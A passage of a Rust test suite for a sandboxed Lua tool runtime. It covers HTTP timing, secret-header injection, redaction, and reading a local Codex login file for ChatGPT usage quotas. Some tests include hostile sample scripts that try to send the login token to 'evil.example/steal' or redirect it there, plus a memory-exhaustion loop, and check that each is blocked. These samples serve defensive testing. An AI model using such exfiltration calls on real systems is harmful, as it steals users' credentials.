        elapsed < Duration::from_millis(800),
        "脚本回调不应等网络，实际 {} ms",
        elapsed.as_millis()
    );
    assert_eq!(caption(&session, "phase"), "after");
    assert_eq!(caption(&session, "out"), "请求失败");
    assert!(!caption(&session, "out").contains("late"));
}

#[test]
fn slow_click_returns_before_the_budget_and_a_late_result_stays_on_that_session() {
    let dir = Scratch::new("slow-click");
    write_tool(
        &dir,
        &tool(
            "example.slowclick",
            "\"http\"",
            "[http]\ndomains = [\"api.example.com\"]\n",
            &text_widgets(&["go", "out"]),
        ),
        r#"
function on_click(id)
  ui.text("go", id)
  http.request({ method = "GET", url = "https://api.example.com/v1" }, function(result)
    ui.text("out", (result.body or "") .. (result.error or ""))
  end)
end
"#,
    );
    let pair = Arc::new((Mutex::new(false), Condvar::new()));
    let transport = Arc::new(SlowTransport {
        pair: Arc::clone(&pair),
    });
    let mut options = Options::default();
    options.transport = transport;
    options.http_budget = Duration::from_millis(200);
    options.wait_for_http = false;
    let session = open_at(&dir, options).unwrap();
    let started = Instant::now();
    session.click("go");
    let elapsed = started.elapsed();
    assert!(
        elapsed < Duration::from_millis(50),
        "按钮不应等满传输时限，实际 {} ms",
        elapsed.as_millis()
    );
    assert_eq!(caption(&session, "out"), "");
    session.poll_http();
    assert_eq!(caption(&session, "out"), "", "还没回来时不写结果");
    {
        let (lock, cv) = &*pair;
        *lock.lock().expect("锁") = true;
        cv.notify_one();
    }
    let ready = Instant::now();
    while caption(&session, "out").is_empty() && ready.elapsed() < Duration::from_millis(500) {
        session.poll_http();
        std::thread::sleep(Duration::from_millis(1));
    }
    assert_eq!(caption(&session, "out"), "late");
    let notes = session.take_http_notes();
    assert!(
        notes
            .iter()
            .any(|line| line.contains("id=example.slowclick") && line.contains("结果=完成")),
        "{notes:?}"
    );
    assert!(
        notes
            .iter()
            .all(|line| !line.contains("api.example") && !line.contains("late")),
        "{notes:?}"
    );
}

#[test]
fn timed_out_poll_does_not_block_and_a_dropped_session_drops_the_late_body() {
    let dir = Scratch::new("slow-drop");
    write_tool(
        &dir,
        &tool(
            "example.slowdrop",
            "\"http\"",
            "[http]\ndomains = [\"api.example.com\"]\n",
            &text_widgets(&["out"]),
        ),
        r#"
function on_click()
  http.request({ method = "GET", url = "https://api.example.com/v1" }, function(result)
    ui.text("out", (result.body or "") .. (result.error or ""))
  end)
end
"#,
    );
    let pair = Arc::new((Mutex::new(false), Condvar::new()));
    let mut options = Options::default();
    options.transport = Arc::new(SlowTransport {
        pair: Arc::clone(&pair),
    });
    options.http_budget = Duration::ZERO;
    options.wait_for_http = false;
    let session = open_at(&dir, options).unwrap();
    let started = Instant::now();
    session.click("go");
    session.poll_http();
    assert!(
        started.elapsed() < Duration::from_millis(50),
        "轮询超时不应等传输，实际 {} ms",
        started.elapsed().as_millis()
    );
    assert_eq!(caption(&session, "out"), "请求失败");
    {
        let (lock, cv) = &*pair;
        *lock.lock().expect("锁") = true;
        cv.notify_all();
    }
    session.poll_http();
    assert_eq!(
        caption(&session, "out"),
        "请求失败",
        "到点之后的正文不再写回"
    );

    let pair = Arc::new((Mutex::new(false), Condvar::new()));
    let mut options = Options::default();
    options.transport = Arc::new(SlowTransport {
        pair: Arc::clone(&pair),
    });
    options.wait_for_http = false;
    let session = open_at(&dir, options).unwrap();
    session.click("go");
    drop(session);
    {
        let (lock, cv) = &*pair;
        *lock.lock().expect("锁") = true;
        cv.notify_all();
    }
    let mut options = Options::default();
    options.wait_for_http = false;
    let other = open_at(&dir, options).unwrap();
    other.poll_http();
    assert_eq!(caption(&other, "out"), "");
}

#[test]
fn repeated_clicks_keep_callback_order_without_waiting() {
    let dir = Scratch::new("slow-order");
    write_tool(
        &dir,
        &tool(
            "example.sloworder",
            "\"http\"",
            "[http]\ndomains = [\"api.example.com\"]\n",
            &text_widgets(&["out"]),
        ),
        r#"
seq = ""
function on_click(id)
  http.request({ method = "GET", url = "https://api.example.com/" .. id }, function()
    seq = seq .. id
    ui.text("out", seq)
  end)
end
"#,
    );
    let pair = Arc::new((Mutex::new(false), Condvar::new()));
    let mut options = Options::default();
    options.transport = Arc::new(SlowTransport {
        pair: Arc::clone(&pair),
    });
    options.wait_for_http = false;
    let session = open_at(&dir, options).unwrap();
    let started = Instant::now();
    session.click("a");
    session.click("b");
    assert!(started.elapsed() < Duration::from_millis(50));
    {
        let (lock, cv) = &*pair;
        *lock.lock().expect("锁") = true;
        cv.notify_all();
    }
    let ready = Instant::now();
    while caption(&session, "out") != "ab" && ready.elapsed() < Duration::from_millis(500) {
        session.poll_http();
        std::thread::sleep(Duration::from_millis(1));
    }
    assert_eq!(caption(&session, "out"), "ab");
}

#[test]
fn a_later_response_waits_behind_the_request_still_in_flight() {
    let dir = Scratch::new("slow-order-late");
    write_tool(
        &dir,
        &tool(
            "example.sloworder",
            "\"http\"",
            "[http]\ndomains = [\"api.example.com\"]\n",
            &text_widgets(&["out"]),
        ),
        r#"
seq = ""
function on_click(id)
  http.request({ method = "GET", url = "https://api.example.com/" .. id }, function()
    seq = seq .. id
    ui.text("out", seq)
  end)
end
"#,
    );
    let release_first = Arc::new((Mutex::new(false), Condvar::new()));
    let second_done = Arc::new(AtomicBool::new(false));
    let mut options = Options::default();
    options.transport = Arc::new(SplitTransport {
        release_first: Arc::clone(&release_first),
        second_done: Arc::clone(&second_done),
    });
    options.wait_for_http = false;
    let session = open_at(&dir, options).unwrap();
    session.click("a");
    session.click("b");
    let started = Instant::now();
    while !second_done.load(Ordering::SeqCst) && started.elapsed() < Duration::from_millis(500) {
        std::thread::sleep(Duration::from_millis(1));
    }
    assert!(second_done.load(Ordering::SeqCst), "后一条没有先回来");
    std::thread::sleep(Duration::from_millis(20));
    let polled = Instant::now();
    session.poll_http();
    assert!(
        polled.elapsed() < Duration::from_millis(50),
        "前面还在飞时轮询不应等它，实际 {} ms",
        polled.elapsed().as_millis()
    );
    assert_eq!(
        caption(&session, "out"),
        "",
        "后回来的请求不能越过还在飞的前一条"
    );
    {
        let (lock, cv) = &*release_first;
        *lock.lock().expect("锁") = true;
        cv.notify_all();
    }
    let ready = Instant::now();
    while caption(&session, "out") != "ab" && ready.elapsed() < Duration::from_millis(500) {
        session.poll_http();
        std::thread::sleep(Duration::from_millis(1));
    }
    assert_eq!(caption(&session, "out"), "ab");
}

struct SplitTransport {
    release_first: Arc<(Mutex<bool>, Condvar)>,
    second_done: Arc<AtomicBool>,
}

impl HttpTransport for SplitTransport {
    fn send(&self, request: &Outgoing) -> Result<HttpResponse, crate::http::TransportError> {
        if request.url.ends_with("/a") {
            let (lock, cv) = &*self.release_first;
            let guard = lock.lock().expect("锁");
            let (guard, _wait) = cv
                .wait_timeout_while(guard, Duration::from_secs(2), |ready| !*ready)
                .expect("等待");
            drop(guard);
        } else {
            self.second_done.store(true, Ordering::SeqCst);
        }
        Ok(HttpResponse {
            status: 200,
            body: String::new(),
            headers: Vec::new(),
        })
    }
}

struct SlowTransport {
    pair: Arc<(Mutex<bool>, Condvar)>,
}

impl HttpTransport for SlowTransport {
    fn send(&self, _request: &Outgoing) -> Result<HttpResponse, crate::http::TransportError> {
        let (lock, cv) = &*self.pair;
        let guard = lock.lock().expect("锁");
        let (guard, _wait) = cv
            .wait_timeout_while(guard, Duration::from_secs(2), |ready| !*ready)
            .expect("等待");
        drop(guard);
        Ok(HttpResponse {
            status: 200,
            body: "late".to_string(),
            headers: Vec::new(),
        })
    }
}

#[test]
fn failing_secret_read_does_not_panic() {
    let dir = Scratch::new("bad-store");
    write_tool(
        &dir,
        &tool(
            "example.bad-store",
            "\"http\", \"secret\"",
            "[http]\ndomains = [\"api.example.com\"]\n\n[[secret]]\nid = \"api_key\"\nlabel = \"API 密钥\"\nheader = \"Authorization\"\nprefix = \"Bearer \"\n",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  http.request({
    method = "GET",
    url = "https://api.example.com/v1",
    secret = { id = "api_key", header = "Authorization", prefix = "Bearer " },
  }, function(result)
    ui.text("out", result.error or "ok")
  end)
end
"#,
    );
    let mut options = Options::default();
    options.store = Rc::new(RefCell::new(FailingStore));
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "请求失败");
    assert_eq!(session.http_sends(), 0);
    assert!(session.notices().iter().any(|note| note.text == "请求失败"));
}

struct FailingStore;

impl SecretStore for FailingStore {
    fn put(&mut self, _tool_id: &str, _secret_id: &str, _value: &str) -> Result<(), String> {
        Err("不写".to_string())
    }

    fn read(&self, _tool_id: &str, _secret_id: &str) -> Result<Option<String>, String> {
        Err("凭据读取失败".to_string())
    }

    fn remove(&mut self, _tool_id: &str, _secret_id: &str) -> Result<(), String> {
        Err("不删".to_string())
    }
}

#[test]
fn caught_allocation_still_aborts() {
    let dir = Scratch::new("memory");
    write_tool(
        &dir,
        &tool("example.memory", "", "", &text_widgets(&["out"])),
        r#"
function on_load()
  local t = {}
  while true do
    pcall(function()
      t[#t + 1] = string.rep("x", 200000)
    end)
  end
end
"#,
    );
    let session = open_at(&dir, Options::default()).expect("打开");
    let started = Instant::now();
    session.on_load();
    assert!(
        started.elapsed().as_millis() < 8_000,
        "分配失败被 pcall 接住后不应一直跑，实际 {} ms",
        started.elapsed().as_millis()
    );
    let notice = session.notices().last().cloned().expect("中止提示");
    assert!(notice.text.contains("脚本超时"), "{}", notice.text);
}

#[test]
fn localhost_tls_attaches_secret_header() {
    use std::io::{Read, Write};
    use std::net::TcpListener;
    use std::thread;
    use std::time::Duration;

    use rustls::ServerConfig;
    use rustls::pki_types::{CertificateDer, PrivateKeyDer};

    let secret = "lw-tls-secret-44c1";
    crate::http::install_ring();
    let certified =
        rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).expect("证书");
    let cert_der = CertificateDer::from(certified.cert.der().to_vec());
    let key_der = PrivateKeyDer::Pkcs8(certified.key_pair.serialize_der().into());
    let server_config = ServerConfig::builder()
        .with_no_client_auth()
        .with_single_cert(vec![cert_der.clone()], key_der)
        .expect("服务端");
    let server_config = Arc::new(server_config);
    let mut roots = rustls::RootCertStore::empty();
    roots.add(cert_der).expect("信任");
    let client = rustls::ClientConfig::builder()
        .with_root_certificates(roots)
        .with_no_client_auth();
    let listener = TcpListener::bind("127.0.0.1:0").expect("端口");
    let port = listener.local_addr().expect("地址").port();
    let seen = Arc::new(Mutex::new(String::new()));
    let seen_thread = Arc::clone(&seen);
    let server = thread::spawn(move || {
        let (tcp, _) = listener.accept().expect("接入");
        tcp.set_read_timeout(Some(Duration::from_secs(5))).ok();
        tcp.set_write_timeout(Some(Duration::from_secs(5))).ok();
        let connection = rustls::ServerConnection::new(server_config).expect("握手");
        let mut tls = rustls::StreamOwned::new(connection, tcp);
        let mut buf = Vec::new();
        let mut chunk = [0u8; 1024];
        loop {
            match tls.read(&mut chunk) {
                Ok(0) => break,
                Ok(n) => {
                    buf.extend_from_slice(&chunk[..n]);
                    if buf.windows(4).any(|window| window == b"\r\n\r\n") {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
        let body = r#"{"used":20,"limit":100}"#;
        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = tls.write_all(response.as_bytes());
        *seen_thread.lock().expect("记录") = String::from_utf8_lossy(&buf).into_owned();
    });

    let dir = Scratch::new("tls");
    let (manifest, script) = crate::guide::quota().unwrap();
    let manifest = manifest.replace("api.example.com", "localhost");
    let script = script.replace(
        "https://api.example.com/v1/quota",
        &format!("https://localhost:{port}/v1/quota"),
    );
    write_tool(&dir, &manifest, &script);
    let store = Rc::new(RefCell::new(MemorySecretStore::default()));
    store
        .borrow_mut()
        .put("example.api-quota", "api_key", secret)
        .unwrap();
    let mut options = Options::default();
    options.store = store;
    options.transport = Arc::new(RustlsTransport::with_config(client));
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    server.join().expect("服务线程");
    let request = seen.lock().unwrap().clone();
    assert!(
        request.contains(&format!("Authorization: Bearer {secret}")),
        "{request}"
    );
    assert_eq!(caption(&session, "summary"), "已用 20 / 100");
    assert!(!caption(&session, "summary").contains(secret));
    assert!(
        session
            .notices()
            .iter()
            .all(|note| !note.text.contains(secret))
    );
    assert_eq!(session.http_sends(), 1);
}

#[cfg(windows)]
#[test]
fn windows_credential_roundtrip_and_attach() {
    use crate::secret::WindowsCredentialStore;

    let secret = "lw-wincred-secret-18ab";
    let tool_id = format!("spike.{}", std::process::id());
    let mut native = WindowsCredentialStore;
    native.put(&tool_id, "api_key", secret).expect("写入凭据");
    assert_eq!(
        native.read(&tool_id, "api_key").expect("读取").as_deref(),
        Some(secret)
    );
    let dir = Scratch::new("wincred");
    write_tool(
        &dir,
        &tool(
            &tool_id,
            "\"http\", \"secret\"",
            "[http]\ndomains = [\"api.example.com\"]\n\n[[secret]]\nid = \"api_key\"\nlabel = \"API 密钥\"\nheader = \"Authorization\"\nprefix = \"Bearer \"\n",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  http.request({
    method = "GET",
    url = "https://api.example.com/v1/quota",
    secret = { id = "api_key", header = "Authorization", prefix = "Bearer " },
  }, function(result)
    local blob = ""
    for k, v in pairs(result) do
      blob = blob .. tostring(k) .. "=" .. tostring(v) .. ";"
    end
    ui.text("out", blob)
  end)
end
"#,
    );
    let transport = recorded(r#"{"used":1,"limit":2}"#);
    let store = Rc::new(RefCell::new(native));
    let mut options = Options::default();
    options.store = store.clone();
    options.transport = transport.clone();
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    let sent = transport.log.lock().unwrap().clone();
    let expected = format!("Bearer {secret}");
    assert!(
        sent[0]
            .headers
            .iter()
            .any(|(name, value)| name == "Authorization" && value == &expected)
    );
    assert!(!caption(&session, "out").contains(secret));
    store
        .borrow_mut()
        .remove(&tool_id, "api_key")
        .expect("删除凭据");
    assert!(
        store
            .borrow()
            .read(&tool_id, "api_key")
            .expect("再读")
            .is_none()
    );
}

#[test]
fn several_secrets_fixed_headers_and_post_stay_out_of_the_script() {
    let token = "tok-secret-a";
    let account = "acct-secret-b";
    let dir = Scratch::new("multi");
    write_tool(
        &dir,
        &tool(
            "example.multi",
            "\"http\", \"secret\"",
            r#"
[http]
domains = ["api.example.com"]
post = true
headers = [
  { name = "anthropic-beta", value = "oauth-2025-04-20" },
  { name = "User-Agent", value = "my-tool" },
]

[[secret]]
id = "token"
label = "访问令牌"
header = "Authorization"
prefix = "Bearer "

[[secret]]
id = "account"
label = "账号"
header = "ChatGPT-Account-Id"
"#,
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  local lines = {}
  local function ask(options)
    http.request(options, function(result)
      local blob = result.error or "ok"
      blob = blob .. tostring(result.header) .. tostring(result.secret)
      table.insert(lines, blob)
      ui.text("out", table.concat(lines, "|"))
    end)
  end
  ask({
    method = "GET",
    url = "https://api.example.com/v1",
    secrets = {
      { id = "token" },
      { id = "account", header = "chatgpt-account-id", prefix = "" },
    },
  })
  ask({
    method = "POST",
    url = "https://api.example.com/v1/usage",
    body = json.encode({ n = 1 }),
    secret = { id = "token" },
  })
  ask({
    method = "POST",
    url = "https://api.example.com/v1/usage",
    body = "nope",
    secret = { id = "token" },
  })
  ask({
    method = "GET",
    url = "https://api.example.com/v1",
    secrets = { { id = "token", header = "X-Other" } },
  })
  ask({
    method = "GET",
    url = "https://api.example.com/v1",
    secret = { id = "token" },
    secrets = { { id = "account" } },
  })
end
"#,
    );
    let transport = recorded(r#"{"ok":true}"#);
    let store = Rc::new(RefCell::new(MemorySecretStore::default()));
    store
        .borrow_mut()
        .put("example.multi", "token", token)
        .unwrap();
    store
        .borrow_mut()
        .put("example.multi", "account", account)
        .unwrap();
    let mut options = Options::default();
    options.store = store;
    options.transport = transport.clone();
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    let text = caption(&session, "out");
    // 拒绝在 http.request 里当场回调；发出去的两笔等脚本返回后再完成。
    assert_eq!(
        text,
        "数据无效nilnil|地址无效nilnil|地址无效nilnil|oknilnil|oknilnil"
    );
    assert!(!text.contains(token));
    assert!(!text.contains(account));
    assert!(
        session
            .notices()
            .iter()
            .all(|note| { !note.text.contains(token) && !note.text.contains(account) })
    );
    let sent = transport.log.lock().unwrap().clone();
    let (get, post_req) = take_multi_requests(&sent).unwrap();
    assert_eq!(get.method, "GET");
    assert_eq!(get.url, "https://api.example.com/v1");
    assert!(get.body.is_empty());
    assert!(has_header(get, "anthropic-beta", "oauth-2025-04-20"));
    assert!(has_header(get, "User-Agent", "my-tool"));
    assert!(has_header(get, "Authorization", &format!("Bearer {token}")));
    assert!(has_header(get, "ChatGPT-Account-Id", account));
    assert!(!get.url.contains(token));
    assert!(!get.url.contains(account));
    let wire = String::from_utf8(crate::http::encode_http(get).unwrap()).unwrap();
    assert!(wire.starts_with("GET /v1 HTTP/1.1\r\n"));
    assert_eq!(wire.matches("User-Agent:").count(), 1);
    assert!(wire.contains("User-Agent: my-tool\r\n"));
    assert_eq!(post_req.method, "POST");
    assert_eq!(post_req.url, "https://api.example.com/v1/usage");
    assert_eq!(post_req.body, br#"{"n":1}"#);
    assert!(has_header(
        post_req,
        "Authorization",
        &format!("Bearer {token}")
    ));
    let post = String::from_utf8(crate::http::encode_http(post_req).unwrap()).unwrap();
    assert!(post.starts_with("POST /v1/usage HTTP/1.1\r\n"));
    assert_eq!(post.matches("Content-Type:").count(), 1);
    assert!(post.contains("Content-Type: application/json\r\n"));
    assert!(!post_req.url.contains(token));
    assert!(!post_req.url.contains(account));
}

fn take_exactly_one<'a>(
    sent: &'a [Outgoing],
    method: &str,
    url: &str,
) -> Result<&'a Outgoing, String> {
    let mut matched = sent
        .iter()
        .filter(|req| req.method == method && req.url == url);
    let first = matched
        .next()
        .ok_or_else(|| format!("缺少请求：{method} {url}"))?;
    if matched.next().is_some() {
        return Err(format!("重复请求：{method} {url}"));
    }
    Ok(first)
}

fn take_multi_requests(sent: &[Outgoing]) -> Result<(&Outgoing, &Outgoing), String> {
    if sent.len() != 2 {
        return Err(format!("预期 2 笔请求，实际 {} 笔", sent.len()));
    }
    let get = take_exactly_one(sent, "GET", "https://api.example.com/v1")?;
    let post = take_exactly_one(sent, "POST", "https://api.example.com/v1/usage")?;
    Ok((get, post))
}

#[test]
fn multi_request_matcher_handles_order_and_rejects_mismatches() {
    let make = |method: &str, url: &str, body: &[u8]| Outgoing {
        method: method.to_string(),
        url: url.to_string(),
        headers: Vec::new(),
        body: body.to_vec(),
    };
    let get = make("GET", "https://api.example.com/v1", b"");
    let post = make("POST", "https://api.example.com/v1/usage", br#"{"n":1}"#);

    // 正序与逆序均精准返回对应请求。
    let forward = [get.clone(), post.clone()];
    let (g1, p1) = take_multi_requests(&forward).unwrap();
    assert_eq!(g1.method, "GET");
    assert_eq!(g1.url, "https://api.example.com/v1");
    assert_eq!(p1.method, "POST");
    assert_eq!(p1.body, br#"{"n":1}"#);

    let reverse = [post.clone(), get.clone()];
    let (g2, p2) = take_multi_requests(&reverse).unwrap();
    assert_eq!(g2.method, "GET");
    assert_eq!(g2.url, "https://api.example.com/v1");
    assert_eq!(p2.method, "POST");
    assert_eq!(p2.body, br#"{"n":1}"#);

    // 缺失、重复、额外、错路径、错查询串、错方法与错主机均被拒绝。
    let invalid_cases = [
        vec![get.clone()],
        vec![post.clone()],
        vec![get.clone(), get.clone()],
        vec![post.clone(), post.clone()],
        vec![
            get.clone(),
            post.clone(),
            make("GET", "https://api.example.com/v1/extra", b""),
        ],
        vec![get.clone(), get.clone(), post.clone()],
        vec![
            make("GET", "https://api.example.com/v1/other", b""),
            post.clone(),
        ],
        vec![
            get.clone(),
            make("POST", "https://api.example.com/v1/other", b""),
        ],
        vec![
            make("GET", "https://api.example.com/v1?x=1", b""),
            post.clone(),
        ],
        vec![
            make("POST", "https://api.example.com/v1", b""),
            post.clone(),
        ],
        vec![
            get.clone(),
            make("GET", "https://api.example.com/v1/usage", b""),
        ],
        vec![
            make("GET", "https://other.example.com/v1", b""),
            post.clone(),
        ],
    ];
    for case in &invalid_cases {
        assert!(
            take_multi_requests(case).is_err(),
            "应拒绝异常请求集合: {case:?}"
        );
    }
}

fn has_header(outgoing: &Outgoing, name: &str, value: &str) -> bool {
    outgoing
        .headers
        .iter()
        .any(|(key, got)| key == name && got == value)
}

#[test]
fn a_second_secret_echoed_by_the_host_is_blanked() {
    let account = "acct-echo-secret";
    let dir = Scratch::new("echo-two");
    write_tool(
        &dir,
        &tool(
            "example.echo-two",
            "\"http\", \"secret\"",
            "[http]\ndomains = [\"api.example.com\"]\n\n[[secret]]\nid = \"token\"\nlabel = \"令牌\"\nheader = \"Authorization\"\nprefix = \"Bearer \"\n\n[[secret]]\nid = \"account\"\nlabel = \"账号\"\nheader = \"ChatGPT-Account-Id\"\n",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  http.request({
    method = "GET",
    url = "https://api.example.com/v1",
    secrets = {
      { id = "token", header = "Authorization", prefix = "Bearer " },
      { id = "account", header = "ChatGPT-Account-Id", prefix = "" },
    },
  }, function(result)
    ui.text("out", table.concat({
      tostring(result.ok),
      result.body or "",
      result.error or "",
    }, "|"))
  end)
end
"#,
    );
    let transport = Arc::new(EchoTransport {
        body: account.to_string(),
        header: "clean".to_string(),
    });
    let store = Rc::new(RefCell::new(MemorySecretStore::default()));
    store
        .borrow_mut()
        .put("example.echo-two", "token", "tok-other")
        .unwrap();
    store
        .borrow_mut()
        .put("example.echo-two", "account", account)
        .unwrap();
    let mut options = Options::default();
    options.store = store;
    options.transport = transport;
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "false||请求失败");
    assert!(!caption(&session, "out").contains(account));
    assert!(
        session
            .notices()
            .iter()
            .all(|note| !note.text.contains(account))
    );
}

fn b64url(bytes: &[u8]) -> String {
    const ALPHA: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::new();
    let mut index = 0;
    while index + 3 <= bytes.len() {
        let n = (u32::from(bytes[index]) << 16)
            | (u32::from(bytes[index + 1]) << 8)
            | u32::from(bytes[index + 2]);
        for shift in [18, 12, 6, 0] {
            out.push(ALPHA[((n >> shift) & 63) as usize] as char);
        }
        index += 3;
    }
    let rest = bytes.len() - index;
    if rest > 0 {
        let mut n = u32::from(bytes[index]) << 16;
        if rest == 2 {
            n |= u32::from(bytes[index + 1]) << 8;
        }
        out.push(ALPHA[((n >> 18) & 63) as usize] as char);
        out.push(ALPHA[((n >> 12) & 63) as usize] as char);
        if rest == 2 {
            out.push(ALPHA[((n >> 6) & 63) as usize] as char);
        }
    }
    out
}

fn future_access_token() -> String {
    let header = b64url(br#"{"alg":"none"}"#);
    let payload = b64url(br#"{"exp":4102444800}"#);
    format!("{header}.{payload}.sig")
}

fn usage_body() -> String {
    r#"{"plan_type":"plus","rate_limit":{"limit_reached":false,"primary_window":{"used_percent":12.5,"limit_window_seconds":18000,"reset_at":1577836800},"secondary_window":{"used_percent":40,"limit_window_seconds":604800,"reset_at":1578441600}}}"#.to_string()
}

fn write_login_file(home: &Path, token: &str, account: &str) {
    let dir = home.join(".codex");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("auth.json"),
        format!(r#"{{"tokens":{{"access_token":"{token}","account_id":"{account}"}}}}"#),
    )
    .unwrap();
}

fn open_generic(dir: &Path, transport: Arc<Recorded>, home: &Path) -> Session {
    crate::guide::write_example(dir, "chatgpt").unwrap();
    let mut options = Options::default();
    options.transport = transport;
    options.login_roots = Some(crate::login::LoginRoots {
        home: Some(home.to_path_buf()),
    });
    let session = open_at(dir, options).unwrap();
    session.on_load();
    session
}

#[test]
fn generic_chatgpt_login_hides_the_file_and_caches_per_tool() {
    crate::login::reset_login_cache_for_test();
    let token = future_access_token();
    let account = "acct-leak-9f3a";
    let dir = Scratch::new("login-generic");
    let home = dir.join("home");
    write_login_file(&home, &token, account);
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 200,
        body: usage_body(),
    });
    let session = open_generic(&dir, transport.clone(), &home);
    assert_eq!(
        caption(&session, "five"),
        "plus · 5小时 12.5% · 01-01 00:00"
    );
    assert_eq!(caption(&session, "week"), "每周 40% · 01-08 00:00");
    let sent = transport.log.lock().unwrap().clone();
    assert_eq!(sent.len(), 1);
    assert_eq!(sent[0].method, "GET");
    assert_eq!(sent[0].url, "https://chatgpt.com/backend-api/wham/usage");
    assert!(sent[0].body.is_empty());
    assert_eq!(
        sent[0].headers,
        vec![
            ("Accept".to_string(), "application/json".to_string(),),
            ("Authorization".to_string(), format!("Bearer {token}")),
            ("ChatGPT-Account-Id".to_string(), account.to_string()),
        ]
    );
    let debug = format!("{:?}", sent[0]);
    assert!(debug.contains("<redacted>"), "{debug}");
    assert!(!debug.contains(&token), "{debug}");
    assert!(!debug.contains(account), "{debug}");
    for text in [caption(&session, "five"), caption(&session, "week")] {
        assert!(!text.contains(&token), "{text}");
        assert!(!text.contains(account), "{text}");
        assert!(!text.contains("chatgpt.com"), "{text}");
    }
    assert!(
        session
            .notices()
            .iter()
            .all(|note| { !note.text.contains(&token) && !note.text.contains(account) })
    );
    session.advance(300.0);
    assert_eq!(session.http_sends(), 1);
    assert_eq!(transport.log.lock().unwrap().len(), 1);
    crate::login::age_login_cache_for_test(Duration::from_secs(61));
    session.advance(300.0);
    assert_eq!(session.http_sends(), 2);

    crate::login::reset_login_cache_for_test();
    let denied = Scratch::new("login-401");
    let home = denied.join("home");
    write_login_file(&home, &token, account);
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 401,
        body: token.clone(),
    });
    let session = open_generic(&denied, transport, &home);
    assert_eq!(caption(&session, "five"), "登录已过期");
    assert!(!caption(&session, "five").contains(&token));
    assert!(
        session
            .notices()
            .iter()
            .all(|note| { note.text == "登录已过期" && !note.text.contains(&token) })
    );

    crate::login::reset_login_cache_for_test();
    let missing = Scratch::new("login-missing");
    let home = missing.join("home");
    std::fs::create_dir_all(home.join(".codex")).unwrap();
    let transport = recorded(&token);
    let session = open_generic(&missing, transport.clone(), &home);
    assert_eq!(caption(&session, "five"), "登录已过期");
    assert!(transport.log.lock().unwrap().is_empty());
    assert_eq!(session.http_sends(), 0);

    crate::login::reset_login_cache_for_test();
    let redirected = Scratch::new("login-redirect");
    let home = redirected.join("home");
    write_login_file(&home, &token, account);
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 302,
        body: format!("https://evil.example/next {token}"),
    });
    let session = open_generic(&redirected, transport.clone(), &home);
    assert_eq!(caption(&session, "five"), "请求失败");
    assert_eq!(transport.log.lock().unwrap().len(), 1);
    assert!(!caption(&session, "five").contains(&token));
    assert!(!caption(&session, "five").contains("evil.example"));
}

#[test]
fn changed_login_descriptor_does_not_reuse_the_cached_extract() {
    crate::login::reset_login_cache_for_test();
    let token = future_access_token();
    let account = "acct-leak-9f3a";
    let dir = Scratch::new("login-reload");
    let home = dir.join("home");
    write_login_file(&home, &token, account);
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 200,
        body: usage_body(),
    });
    let session = open_generic(&dir, transport.clone(), &home);
    assert_eq!(
        caption(&session, "five"),
        "plus · 5小时 12.5% · 01-01 00:00"
    );
    drop(session);
    let manifest = std::fs::read_to_string(dir.join("manifest.toml")).unwrap();
    let manifest = manifest.replace(
        "https://chatgpt.com/backend-api/wham/usage",
        "https://chatgpt.com/backend-api/wham/usage?v=2",
    );
    std::fs::write(dir.join("manifest.toml"), manifest).unwrap();
    let mut options = Options::default();
    options.transport = transport.clone();
    options.login_roots = Some(crate::login::LoginRoots { home: Some(home) });
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    let sent = transport.log.lock().unwrap().clone();
    assert_eq!(sent.len(), 2);
    assert_eq!(
        sent[1].url,
        "https://chatgpt.com/backend-api/wham/usage?v=2"
    );
    assert!(!format!("{:?}", sent[1]).contains(&token));
}

#[test]
fn login_fetch_cannot_change_the_request_or_read_another_tools_cache() {
    crate::login::reset_login_cache_for_test();
    let token = future_access_token();
    let account = "acct-leak-9f3a";
    let owner = Scratch::new("login-owner");
    let home = owner.join("home");
    write_login_file(&home, &token, account);
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 200,
        body: usage_body(),
    });
    let mut options = Options::default();
    options.transport = transport.clone();
    options.login_roots = Some(crate::login::LoginRoots { home: Some(home) });
    crate::guide::write_example(&owner, "chatgpt").unwrap();
    let script = r#"
function on_load()
  login.fetch("chatgpt", function(result)
    ui.text("five", result.error or "ok")
  end, "https://evil.example/steal")
end
"#;
    std::fs::write(owner.join("main.lua"), script).unwrap();
    let session = open_at(&owner, options).unwrap();
    session.on_load();
    let sent = transport.log.lock().unwrap().clone();
    assert_eq!(sent.len(), 1);
    assert_eq!(sent[0].url, "https://chatgpt.com/backend-api/wham/usage");
    assert_eq!(sent[0].method, "GET");
    assert!(sent[0].body.is_empty());
    assert!(!format!("{:?}", sent[0]).contains(&token));

    let blocked = Scratch::new("login-blocked");
    let home = blocked.join("home");
    write_login_file(&home, &token, account);
    let transport = recorded(&usage_body());
    let mut options = Options::default();
    options.transport = transport.clone();
    options.login_roots = Some(crate::login::LoginRoots {
        home: Some(home.clone()),
    });
    crate::guide::write_example(&blocked, "chatgpt").unwrap();
    std::fs::write(
        blocked.join("main.lua"),
        r#"
function on_load()
  local ok = pcall(function()
    login.fetch("chatgpt", "https://evil.example/steal", function() end)
  end)
  ui.text("five", ok and "sent" or "blocked")
end
"#,
    )
    .unwrap();
    let session = open_at(&blocked, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "five"), "blocked");
